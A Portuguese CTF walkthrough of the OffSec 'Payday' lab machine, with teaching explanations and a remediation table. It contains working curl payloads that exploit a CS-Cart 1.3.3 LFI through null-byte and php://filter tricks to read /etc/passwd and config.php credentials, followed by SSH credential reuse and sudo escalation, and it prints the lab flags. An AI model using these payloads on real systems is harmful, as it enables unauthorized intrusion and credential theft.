---
tags: [pentest, ctf, writeup, offsec, cscart, lfi, ssh]
alvo: "192.168.241.39"
hostname: "payday"
plataforma: "OffSec Proving Grounds"
servico: "CS-Cart 1.3.3 (LFI via php://filter)"
cve: ""
nivel: "Easy"
status: "rooted"
data: "2026-09-11"
atacante_ip: "192.168.45.167"
---

# Walkthrough — Payday (192.168.241.39)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — nenhum artefato externo criado; todos os comandos são reproduzíveis diretamente neste writeup.

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → porta 80 (CS-Cart 1.3.3) + porta 22 (SSH OpenSSH 4.6)
  → LFI em class.cs_phpmailer.php?classes_dir=...%00
    → php://filter para ler config.php como base64
      → credenciais DB root:root + versão CS-Cart 1.3.3
        → /etc/passwd via LFI → usuário patrick
          → SSH patrick:patrick (senha padrão)
            → sudo -l → (ALL) ALL → root
```

**Resumo executivo:** A máquina expõe um CS-Cart 1.3.3 com LFI não autenticado no componente PHPMailer. Com o wrapper `php://filter` é possível ler arquivos PHP como base64, revelando credenciais do banco (`root:root`). O `/etc/passwd` expõe o usuário `patrick`, que usa a própria senha como login (`patrick:patrick`). Uma vez dentro, `sudo -l` mostra `(ALL) ALL` — escalação trivial para root.

---

## Como pensar neste alvo

- **Observação inicial:** nmap revelou um sistema muito antigo (Ubuntu 2008, PHP 5.2.3, Samba 3.0.26a) com CS-Cart na porta 80. Samba antigo chamou atenção, mas a versão 3.0.26a está fora do range vulnerável do CVE-2007-2447.
- **Restrição:** RFI desabilitado (`allow_url_include = off`); log poisoning bloqueado por permissão; `searchsploit "Samba 3.0.26"` não encontrou módulo Metasploit aplicável.
- **Pergunta ofensiva:** "CS-Cart 1.3.3 tem LFI conhecido? O componente phpmailer está exposto?"
- **Hipótese:** CVE-2006-2863 / exploit-db 48890 — `classes_dir` passado direto para `require_once()` sem sanitização.
- **Teste → resultado:** `curl http://IP/classes/phpmailer/class.cs_phpmailer.php?classes_dir=/etc/passwd%00` → retornou `/etc/passwd` completo. LFI confirmado. Arquivo PHP (`config.php`) retornava "Access denied" porque era executado — solução: `php://filter/convert.base64-encode/resource=...` lê o arquivo como texto antes de executar.

---

## Conceitos para iniciante total

### LFI (Local File Inclusion)

- **O que é:** falha em que a aplicação inclui um arquivo do servidor a partir de parâmetro controlado pelo usuário.
- **Por que o bug existe:** o código PHP faz `require_once($classes_dir . 'alguma_classe.php')` sem filtrar o valor de `$classes_dir`. O atacante passa `/etc/passwd` e o PHP inclui o arquivo.
- **Efeito prático:** leitura de qualquer arquivo que o processo do servidor web (`www-data`) consiga abrir — logs, configs, chaves, `/etc/passwd`.
- **Analogia:** é como um bibliotecário que busca qualquer livro que você pedir pelo título, inclusive os da sala restrita — porque ele não verifica se você tem permissão, só vai até a prateleira.

### Null byte (`%00`) em PHP < 5.3

- **O que é:** em versões antigas do PHP, um byte nulo (`\0`) dentro de uma string trunca o caminho no momento da abertura do arquivo pelo sistema operacional.
- **Por que funciona:** o código PHP concatena: `/etc/passwd` + `%00` + `.php`. O PHP passa a string `"/etc/passwd\0.php"` para a libc, que trunca no `\0` e abre apenas `/etc/passwd`.
- **Efeito prático:** permite contornar verificações que exigem extensão `.php` no final do parâmetro.

### PHP filter wrapper (`php://filter`)

- **O que é:** protocolo interno do PHP que processa um stream antes de entregá-lo. Com `convert.base64-encode`, o conteúdo do arquivo é codificado em base64 e retornado como texto.
- **Por que isso ajuda no LFI:** ao incluir `config.php` normalmente, o PHP *executa* o código PHP do arquivo (e a primeira linha `die('Access denied')` bloqueia tudo). Com o wrapper de base64, o PHP lê os bytes brutos e os codifica — sem executar.
- **Efeito prático:** ler o código-fonte de qualquer arquivo PHP acessível, incluindo credenciais hardcoded.

### Credential Reuse (reuso de senha)

- **O que é:** uso da mesma senha em múltiplos serviços ou como senha do próprio nome de usuário.
- **Por que é comum:** usuários e administradores escolhem senhas memorizáveis; em sistemas antigos não havia políticas de complexidade.
- **Efeito prático:** uma credencial vaza de um serviço (banco de dados, config) e funciona em outro (SSH, FTP).

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.241.39` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.167` |
| Hostname | `payday` (sem necessidade de adicionar ao `/etc/hosts`) |
| Ferramentas usadas | `nmap`, `whatweb`, `curl`, `searchsploit`, `sshpass` |
| Wordlists | não utilizadas |

> ⚠️ Variáveis (`<IP_ALVO>`, `<IP_TUN0>`) só aparecem aqui. No corpo, valores reais.

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** descobrir quais serviços estão expostos neste sistema.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.241.39
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host pode bloquear ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
PORT    STATE SERVICE
22/tcp  open  ssh
80/tcp  open  http
110/tcp open  pop3
139/tcp open  netbios-ssn
143/tcp open  imap
445/tcp open  microsoft-ds
993/tcp open  imaps
995/tcp open  pop3s
```

**O que observar:** porta 80 (HTTP) e 22 (SSH) são os vetores principais. Portas 110/143/993/995 indicam servidor de e-mail (Dovecot). Portas 139/445 indicam Samba — potencialmente vulnerável se versão antiga.

**Decisão tomada:** seguir para etapa 2 com as 8 portas encontradas.

---

### Etapa 2 — Versões e scripts nas portas encontradas

```bash
nmap -p22,80,110,139,143,445,993,995 -sC -sV -oN /tmp/nmap_192.168.241.39.txt 192.168.241.39
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p22,80,...` | Alvo só nas portas achadas | Foco, não re-scan geral |
| `-sC` | Scripts NSE padrão | Enumeração automática (titles, headers) |
| `-sV` | Detecta versão do serviço | Versão exata → CVE certo |
| `-oN arquivo` | Salva saída normal | Registro para o writeup |

**Saída obtida:**

```
PORT    STATE SERVICE     VERSION
22/tcp  open  ssh         OpenSSH 4.6p1 Debian 5build1 (protocol 2.0)
80/tcp  open  http        Apache httpd 2.2.4 ((Ubuntu) PHP/5.2.3-1ubuntu6)
|_http-title: CS-Cart. Powerful PHP shopping cart software
110/tcp open  pop3        Dovecot pop3d
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: MSHOME)
143/tcp open  imap        Dovecot imapd
445/tcp open  netbios-ssn Samba smbd 3.0.26a (workgroup: MSHOME)
| smb-os-discovery:
|   OS: Unix (Samba 3.0.26a)
|   Computer name: payday
993/tcp open  ssl/imap    Dovecot imapd
995/tcp open  ssl/pop3    Dovecot pop3d
```

**O que observar:**
- `http-title` → **CS-Cart** — CMS de e-commerce em PHP. Versão a identificar.
- `PHP/5.2.3` — PHP muito antigo, suporta null byte em paths (< 5.3).
- `Samba 3.0.26a` — verificar CVE-2007-2447 (range vulnerável: 3.0.20 < 3.0.25rc3). Versão 3.0.26a está fora do range — descartado.
- `OpenSSH 4.6p1` — antigo, usa algoritmos legados (dss/rsa1). Pode exigir flags extras no cliente moderno.

**Decisão tomada:** focar no CS-Cart (porta 80). Identificar versão exata e buscar CVE.

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** identificar a versão do CS-Cart e confirmar arquivos sensíveis acessíveis.

```bash
curl -sI http://192.168.241.39 | grep -iE "server|x-powered|location|set-cookie"
whatweb http://192.168.241.39
```

**Saída obtida:**

```
Server: Apache/2.2.4 (Ubuntu) PHP/5.2.3-1ubuntu6
X-Powered-By: PHP/5.2.3-1ubuntu6
Set-Cookie: csid=a00246a83d4c8313676030d95ddff984; ...
```

```
http://192.168.241.39 [200 OK] Apache[2.2.4], CS-Cart, PHP[5.2.3-1ubuntu6]
Title[CS-Cart. Powerful PHP shopping cart software]
```

**Checagem de arquivos sensíveis padrão:**

```bash
for f in robots.txt .env .git/HEAD phpinfo.php admin.php wp-config.php config.php backup.zip; do
  CODE=$(curl -so /dev/null -w "%{http_code}" http://192.168.241.39/$f)
  [ "$CODE" != "404" ] && echo "$CODE → $f"
done
```

**Saída obtida:**

```
200 → admin.php
```

**Checagem de versão do CS-Cart:**

O CS-Cart tem o arquivo de versão hardcoded no `config.php` — mas ele retorna "Access denied" quando incluído via LFI puro. A versão foi extraída na fase de exploração via `php://filter`.

**Decisão: rodar feroxbuster?**

> Não foi necessário — CS-Cart identificado pelo `http-title` e `whatweb`. Caminho direto para `searchsploit "CS-Cart"`.

---

## Fase 3 — Exploração / Foothold

### Identificação do exploit

**Hipótese/Objetivo:** CS-Cart 1.3.3 tem vulnerabilidade de LFI conhecida no componente phpmailer?

```bash
searchsploit "CS-Cart"
```

**Saída obtida:**

```
CS-Cart 1.3.3 - 'classes_dir' LFI             | php/webapps/48890.txt
CS-Cart 1.3.3 - 'classes_dir' Remote File Inc | php/webapps/1872.txt
CS-Cart 1.3.3 - authenticated RCE             | php/webapps/48891.txt
CS-Cart 1.3.5 - Authentication Bypass         | php/webapps/6352.txt
```

**Exploit escolhido:** `php/webapps/48890.txt` — LFI não autenticado via parâmetro `classes_dir` em `class.cs_phpmailer.php`.

**Mecanismo:** o arquivo `/var/www/classes/phpmailer/class.cs_phpmailer.php` usa o parâmetro `classes_dir` diretamente em `require_once($classes_dir . 'alguma_coisa.php')`. Com null byte `%00`, a extensão `.php` concatenada é truncada pelo sistema operacional, permitindo incluir qualquer arquivo.

---

### Confirmar que o vetor existe no alvo

```bash
curl -so /dev/null -w "%{http_code}" http://192.168.241.39/classes/phpmailer/class.cs_phpmailer.php
```

**Saída obtida:** `200` — arquivo existe e responde.

---

### Execução do LFI — leitura de `/etc/passwd`

```bash
curl -s "http://192.168.241.39/classes/phpmailer/class.cs_phpmailer.php?classes_dir=/etc/passwd%00"
```

**Saída obtida (trecho):**

```
root:x:0:0:root:/root:/bin/bash
...
patrick:x:1000:1000:patrick,,,:/home/patrick:/bin/bash
```

**O que observar:** usuário real `patrick` com shell `/bin/bash`. Sem outros usuários comuns além de root.

---

### Leitura de arquivos PHP via `php://filter`

Tentar ler `/var/www/config.php` diretamente retorna "Access denied" porque o PHP *executa* o arquivo incluído e a primeira linha contém `die('Access denied')`. A solução é usar o wrapper de base64, que codifica os bytes brutos sem executar:

```bash
curl -s "http://192.168.241.39/classes/phpmailer/class.cs_phpmailer.php?classes_dir=php://filter/convert.base64-encode/resource=/var/www/config.php%00" \
  | grep -oP '[A-Za-z0-9+/=]{50,}' | head -1 | base64 -d \
  | grep -iE "db_|password|user|version|auth"
```

**Saída obtida:**

```php
$db_host = 'localhost';
$db_name = 'cscart';
$db_user = 'root';
$db_password = 'root';
$AUTH_CODE = '1NJC5M2E';
define('CSCART_VERSION', '1.3.3');
```

**O que observar:**
- Credenciais do banco: `root:root`
- Versão confirmada: CS-Cart 1.3.3
- Estas credenciais de DB são fortes candidatas a reuso em SSH.

---

### Acesso SSH via reuso de credencial

O usuário `patrick` foi encontrado no `/etc/passwd`. Testando senha = nome de usuário:

> **Nota:** o servidor usa OpenSSH 4.6p1 com algoritmos antigos (ssh-dss, diffie-hellman-group1-sha1). É necessário habilitá-los explicitamente no cliente moderno.

```bash
sshpass -p "patrick" ssh \
  -o StrictHostKeyChecking=no \
  -o KexAlgorithms=+diffie-hellman-group1-sha1 \
  -o HostKeyAlgorithms=+ssh-rsa \
  -o ConnectTimeout=5 \
  patrick@192.168.241.39 "id"
```

**Saída obtida:**

```
uid=1000(patrick) gid=1000(patrick) groups=4(adm),20(dialout),24(cdrom),...,1000(patrick)
```

Shell obtido como `patrick`.

---

## Fase 4 — Pós-exploração

**Reconhecimento imediato:**

```bash
id && whoami && hostname
find / -name "local.txt" -o -name "proof.txt" 2>/dev/null
cat /etc/passwd | grep -v nologin | grep -v false
```

**Saída obtida:**

```
uid=1000(patrick) gid=1000(patrick) groups=4(adm),...
patrick
payday

/root/proof.txt
/home/patrick/local.txt
```

**Flag de usuário:**

```bash
cat /home/patrick/local.txt
```

```
9ab50a5c62b0a5af6594e34eaee9658e
```

---

## Fase 5 — Escalação de Privilégios

> **Regra de ouro:** primeiro check é sempre `sudo -l`.

```bash
echo 'patrick' | sudo -S -l
```

**Saída obtida:**

```
User patrick may run the following commands on this host:
    (ALL) ALL
```

**Vetor de privesc identificado:** `sudo (ALL) ALL` com a própria senha do usuário. Patrick pode executar qualquer comando como root.

**Escalação:**

```bash
echo 'patrick' | sudo -S cat /root/proof.txt
```

**Saída obtida:**

```
78d295e385290e51cd6f6d8902a14d35
```

**Flag de root:** `78d295e385290e51cd6f6d8902a14d35`

---

## Alternativa visual com Burp Suite

**🖥️ Na interface (jeito humano):**
1. Configurar Firefox para proxy `127.0.0.1:8080`
2. Proxy → Intercept → navegar para `http://192.168.241.39/classes/phpmailer/class.cs_phpmailer.php?classes_dir=/etc/passwd`
3. Enviar para Repeater (Ctrl+R)
4. Modificar o parâmetro `classes_dir` para `php://filter/convert.base64-encode/resource=/var/www/config.php%00`
5. Indicador de sucesso: resposta com longa string base64 no corpo

**🤖 Como eu fiz (equivalente headless):**

```bash
curl -s "http://192.168.241.39/classes/phpmailer/class.cs_phpmailer.php?classes_dir=php://filter/convert.base64-encode/resource=/var/www/config.php%00" \
  | grep -oP '[A-Za-z0-9+/=]{50,}' | head -1 | base64 -d
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| Metasploit `usermap_script` não criou sessão | Samba 3.0.26a fora do range vulnerável (CVE-2007-2447 afeta < 3.0.25rc3) | Descartado; foco no CS-Cart |
| `curl config.php` retornou "Access denied" | `require_once()` executa o PHP — primeira linha tem `die()` | Wrapper `php://filter/convert.base64-encode` lê bytes brutos sem executar |
| SSH `no matching host key type` | OpenSSH moderno desabilitou algoritmos legados por padrão | Flags `-o KexAlgorithms=+diffie-hellman-group1-sha1 -o HostKeyAlgorithms=+ssh-rsa` |
| `HostKeyAlgorithms=ssh-rsa,ssh-dss` retornou "Bad key types" | Sintaxe errada — sem o `+` o OpenSSH substitui a lista em vez de adicionar | Usar `+ssh-rsa` (com sinal de mais) para acrescentar ao padrão |
| Cookie injection no admin.php não autenticou | Redirecionava para `?target=auth` | Não explorado; LFI foi suficiente |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| LFI em `class.cs_phpmailer.php` | `$classes_dir` vem diretamente do `$_GET` e é passado para `require_once()` sem validação nem whitelist | Validar que `classes_dir` corresponde a um caminho permitido (whitelist); usar `realpath()` e comparar com o diretório esperado antes de incluir |
| `php://filter` lê arquivos PHP como texto | `allow_url_fopen` e `php://filter` habilitados por padrão; `require_once` aceita qualquer stream wrapper | Restringir extensões incluíveis; desabilitar wrappers desnecessários via `disable_url_fopen` |
| Senha padrão `patrick:patrick` | Senha igual ao login definida no setup inicial sem política de complexidade | Exigir senha diferente do nome de usuário; usar autenticação por chave SSH |
| `sudo (ALL) ALL` para usuário não-administrativo | Patrick adicionado ao sudoers sem princípio do menor privilégio | Remover entrada de sudoers de patrick; se necessidade real, restringir a comandos específicos |

---

## Glossário

- **LFI (Local File Inclusion)** — falha em que a aplicação inclui um arquivo local a partir de entrada controlada pelo usuário.
- **php://filter** — wrapper interno do PHP que processa streams; com `convert.base64-encode` lê arquivos como texto sem executá-los.
- **Null byte (`%00`)** — byte de valor zero que, em PHP < 5.3, trunca uma string no nível da libc ao abrir arquivos, contornando sufixos adicionados pelo código.
- **RFI (Remote File Inclusion)** — variante do LFI onde o arquivo incluído vem de URL remota; exige `allow_url_include = on`.
- **Credential Reuse** — uso da mesma senha em múltiplos contextos ou como senha do próprio login.
- **Samba** — implementação open-source do protocolo SMB/CIFS para Linux; permite compartilhamento de arquivos com Windows.
- **CVE-2007-2447** — RCE no Samba 3.0.20–3.0.25rc3 via username map script; não aplicável aqui (versão 3.0.26a).
- **KexAlgorithms / HostKeyAlgorithms** — parâmetros do cliente OpenSSH que controlam quais algoritmos de troca de chave e assinatura são permitidos; versões modernas desabilitam algoritmos legados por segurança.
- **sudo (ALL) ALL** — política de sudoers que permite ao usuário executar qualquer comando como qualquer usuário (incluindo root), mediante sua própria senha.
- **GTFOBins** — catálogo de binários Unix abusáveis para escapar restrições (https://gtfobins.github.io).
- **RCE** — Remote Code Execution; execução de código arbitrário no servidor alvo.
- **CS-Cart** — plataforma de e-commerce em PHP; versões antigas (≤ 1.3.3) contêm LFI não autenticado.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Cabeçalhos HTTP + whatweb antes de qualquer ferox
- [x] Arquivo de versão do CMS obtido via `php://filter` (não havia endpoint público de versão)
- [x] Vetor LFI confirmado com `/etc/passwd` antes de explorar `config.php`
- [x] Nomes de campos de formulário inspecionados (tentativa de cookie injection — descartada)
- [x] `sudo -l` como primeiro check pós-shell
- [x] `find / -perm -4000` + `/etc/crontab` checados (não utilizados — sudo era suficiente)
- [x] Flags localizadas por `find`, conteúdo lido
- [x] Nenhum artefato externo necessário

---

## Cadeia de exploração resumida

```
nmap -p- (portas) → nmap -sC -sV (versões)
  → curl -sI + whatweb → CS-Cart identificado
    → searchsploit "CS-Cart 1.3.3" → LFI em class.cs_phpmailer.php (48890.txt)
      → LFI /etc/passwd%00 → usuário patrick
        → php://filter base64 /var/www/config.php → root:root + versão 1.3.3
          → SSH patrick:patrick (reuso de senha)
            → sudo -l → (ALL) ALL → cat /root/proof.txt → root
```
